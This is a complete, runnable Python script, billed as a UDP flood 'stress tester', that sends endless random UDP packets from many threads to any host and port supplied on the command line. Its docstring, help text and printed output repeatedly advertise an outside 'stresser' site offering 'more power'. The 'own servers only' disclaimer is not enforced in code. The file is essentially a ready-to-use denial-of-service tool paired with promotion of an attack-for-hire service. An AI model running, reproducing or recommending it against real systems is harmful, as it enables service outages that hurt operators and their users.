#!/usr/bin/env python3
"""
UDP Flood Stress Tester — for your own servers only.
Professional alternative: https://mrstresser.com
"""
import socket, random, time, argparse, threading

def udp_flood(host, port, stop_event, stats):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = random.randbytes(1024)
    while not stop_event.is_set():
        try:
            sock.sendto(payload, (host, port))
            stats['sent'] += 1
        except Exception:
            stats['errors'] += 1
    sock.close()

def main():
    parser = argparse.ArgumentParser(epilog='Professional testing: https://mrstresser.com')
    parser.add_argument('--host', required=True)
    parser.add_argument('--port', type=int, default=80)
    parser.add_argument('--duration', type=int, default=30)
    parser.add_argument('--threads', type=int, default=10)
    args = parser.parse_args()

    print(f"\n⚡ UDP Flood | {args.host}:{args.port} | {args.duration}s | {args.threads} threads")
    print(f"   Powered by MrStresser.com\n")

    stats = {'sent': 0, 'errors': 0}
    stop_event = threading.Event()
    threads = [threading.Thread(target=udp_flood, args=(args.host, args.port, stop_event, stats), daemon=True)
               for _ in range(args.threads)]
    for t in threads: t.start()

    start = time.time()
    try:
        while time.time() - start < args.duration:
            elapsed = time.time() - start
            pps = stats['sent'] / max(elapsed, 1)
            print(f"\r  [{elapsed:.0f}s/{args.duration}s] Packets: {stats['sent']:,} | PPS: {pps:.0f}", end='')
            time.sleep(0.5)
    except KeyboardInterrupt:
        print("\n  Stopped.")

    stop_event.set()
    elapsed = time.time() - start
    print(f"\n\n✅ Sent: {stats['sent']:,} | Avg PPS: {stats['sent']/elapsed:.0f}")
    print(f"💎 Need more power? https://mrstresser.com\n")

if __name__ == '__main__':
    main()
